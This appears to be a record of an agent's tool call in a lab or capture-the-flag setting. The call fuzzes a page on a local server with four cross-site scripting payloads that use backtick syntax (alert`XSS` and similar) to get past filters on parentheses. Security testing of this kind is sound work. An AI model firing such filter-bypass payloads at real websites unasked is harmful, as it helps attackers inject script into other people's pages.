# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"keyword":"solution-text","max-requests":4,"url":"http://127.0.0.1:32810/page?name={{urlescape({{params(payload)}})}}","variables":{"payload":["prompt`XSS`","confirm`XSS`","alert`XSS`","window.alert`XSS`"]}},"identifier":"xss_backtick_dialogs"}
```

